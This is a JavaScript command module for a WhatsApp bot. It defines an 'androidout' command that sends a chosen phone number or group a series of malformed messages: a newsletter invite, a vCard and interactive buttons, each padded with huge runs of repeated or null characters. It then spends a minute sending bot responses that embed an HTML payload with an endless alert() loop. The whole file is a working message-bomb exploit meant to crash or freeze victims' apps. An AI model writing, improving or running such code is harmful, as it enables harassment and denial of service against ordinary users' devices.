'use strict';

async function ForceNoNyocot(sock, target) {
  const duration = 60000;
  const interval = 2500;
  const iterations = duration / interval;

  const sleep = (ms) => new Promise(r => setTimeout(r, ms));

  const isGroup = target.endsWith('@g.us');
  const relayOpts = isGroup ? { participant: target } : {};

  const lexxx = {
    viewOnceMessage: {
      message: {
        newsletterAdminInviteMessage: {
          // FIXED: Valid JID to prevent jidDecode crash
          newsletterJid: "120363406089612345@newsletter",
          newsletterName: "ြ".repeat(9000),
          caption: "ြ".repeat(9000),
          inviteExpiration: 253402300799000,
          newsletterThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDABsSFBcUERsXFhceHBsgKEIrKCUlKFE6PTBCYFVlZF9VXVtqeJmBanGQc1tdhbWGkJ6jq62rZ4C8ybqmx5moq6T/2wBDARweHigjKE4rK06kbl1upKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKSkpKT/wgARCABIAEgDASIAAhEBAxEB/8QAGgAAAgMBAQAAAAAAAAAAAAAAAAUCAwQBBv/EABcBAQEBAQAAAAAAAAAAAAAAAAABAAP/2gAMAwEAAhADEAAAAN6N2jz1pyXxRZyu6NkzGrqzcHA0RukdlWTXqRmWLjrUwTOVm3OAXETtFZa9RN4tCZzV18lsll0y9OVmbmkcpbJslDflsuz7JafOepX0VEDrcjDpT6QLC4DrxaFFgHL/xAAaEQADAQEBAQAAAAAAAAAAAAAAARExAhEh/9oACAECAQE/AELJqiE/ELR5EdaJmxHWxfIjqLZ//8QAGxEAAgMBAQEAAAAAAAAAAAAAAAECEBEhMUH/2gAIAQMBAT8AZ9MGsdMzTcQuumR8GjymQfCQ+0yIxiP/xAArEAABBAECBQQCAgMAAAAAAAABAAIDEQQSEyIiIzFRMjNBYRBxExQkQoH/2gAIAQEAAT8Af6Ssn3SpXbWEpjHOcOHAlN6MQBJH6RiMkJdRIWVEYnhwYWg+VpJt5P1+H+g/pZHulZR6axHi9rvjso5GuYLFoT7H7QWgFavKHMY0UeK0U8zx4QUh5D+lOeqVMLYq2vFeVE7yNpExH7MpjvtSDcy1A6xSc4jsi/gtQyDyx/LioySA34C//4AAwD/2Q=="
        }
      }
    }
  };

  await sock.relayMessage(target, lexxx, relayOpts);

  const msg3 = {
    ephemeralMessage: {
      message: {
        contactMessage: {
          displayName: "\u0000".repeat(75000),
          vcard: `BEGIN:VCARD
VERSION:3.0
N:;${"\u0000".repeat(7500)}
FN:${"\u0000".repeat(7500)}
ORG:${"\u0000".repeat(7500)}
X-WA-BIZ-DESCRIPTION:${"\u0000".repeat(7500)}
TEL;type=CELL;type=VOICE;waid=999999999:999999999
END:VCARD`,
          contextInfo: {
            quotedMessage: {
              conversation: "NanasMuda",
            },
            participant: target,
            groupMentions: [],
            entryPointConversionSource: "non_contact",
            entryPointConversionApp: "whatsapp",
            entryPointConversionDelaySeconds: 467593
          }
        }
      }
    }
  };

  const msg2 = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          header: {
            title: "iamlexzymods",
          },
          body: {
            text: "LexzyMods - Executed¿!",
          },
          nativeFlowMessage: {
            buttons: [
              {
                name: "cta_call",
                buttonParamsJson: JSON.stringify({
                  display_text: "ꦽ".repeat(75000),
                  phone_number: "00000000000000"
                })
              },
              {
                name: "cta_call",
                buttonParamsJson: JSON.stringify({
                  display_text: "ꦽ".repeat(75000),
                  phone_number: "00000000000000"
                })
              }
            ],
            version: 3
          }
        }
      }
    }
  };

  await sock.relayMessage(target, msg3, relayOpts);
  await sock.relayMessage(target, msg2, relayOpts);

  let i = 0;
  while (i < iterations) {
    try {
      const id = Math.random().toString(36),
        mid = id.toUpperCase(),
        primitive = {
          __typename: 'GenAIaeacdsnwHtmlPrimitive',
          payload: '<!doctype html><html><body><script>while(true){alert("LexzyMods - Executed Lock Makklo");}</script></body></html>',
          trusted_sources: []
        },
        view_model = {
          __typename: 'GenAISingleLayoutViewModel',
          primitive: primitive
        },
        section = {
          __typename: 'GenAIUnifiedResponseSection',
          view_model: view_model
        },
        unified = {
          __typename: 'XMSGGenAIUnifiedResponse',
          response_id: id,
          sections: [section]
        },
        contextInfo = {
          forwardingScore: 99999,
          isForwarded: true,
          forwardOrigin: 4,
          expiration: 0,
          ephemeralSettingTimestamp: Date.now(),
          disappearingMode: {
            initiator: 0,
            trigger: 1
          },
          afterReadDuration: 1
        },
        msg = {
          messageContextInfo: {
            deviceListMetadata: {},
            deviceListMetadataVersion: 2,
            botMetadata: {
              messageDisclaimerText: '',
              botResponseId: id
            }
          },
          botForwardedMessage: {
            message: {
              richResponseMessage: {
                messageType: 1,
                response_id: id,
                submessages: [],
                unifiedResponse: {
                  data: Buffer.from(JSON.stringify(unified)).toString('base64')
                },
                contextInfo: contextInfo
              }
            }
          }
        };

      await sock.relayMessage(target, msg, { messageId: mid });
      await sleep(1000);
      await sock.relayMessage(target, {
        botForwardedMessage: {
          message: {
            protocolMessage: {
              key: {
                remoteJid: target,
                fromMe: true,
                id: mid
              },
              type: 14,
              editedMessage: msg
            }
          }
        }
      }, { messageId: id + '2' });
    } catch (e) {}

    if (i < iterations - 1) {
      await sleep(interval);
    }

    i++;
  }
}

module.exports = [{
  name: 'androidout',
  category: 'premium',
  desc: 'Android out command',
  handler: async (ctx) => {
    const { args, reply, sock, from } = ctx;
    
    // Parse target from args (first argument is number)
    let rawTarget = String(args?.[0] || '').trim();
    let target = '';

    if (rawTarget) {
      if (rawTarget.includes('@s.whatsapp.net') || rawTarget.includes('@g.us')) {
        target = rawTarget;
      } else {
        const cleanedNumber = rawTarget.replace(/\D/g, '');
        if (cleanedNumber.length > 5) {
          target = cleanedNumber + '@s.whatsapp.net';
        }
      }
    } else if (from && (from.includes('@s.whatsapp.net') || from.includes('@g.us'))) {
      target = from;
    }

    if (!target) {
      return reply('❌ Valid number ya group JID do.\nExample: .androidout 923001234567');
    }

    await reply(`🤖 Starting Android Out on ${target}...`);
    
    // Call the actual function
    try {
      await ForceNoNyocot(sock, target);
      await reply(`✅ Android Out completed on ${target}`);
    } catch (err) {
      console.error('[ANDROIDOUT ERROR]', err);
      await reply(`❌ Error: ${err.message}`);
    }
  }
}];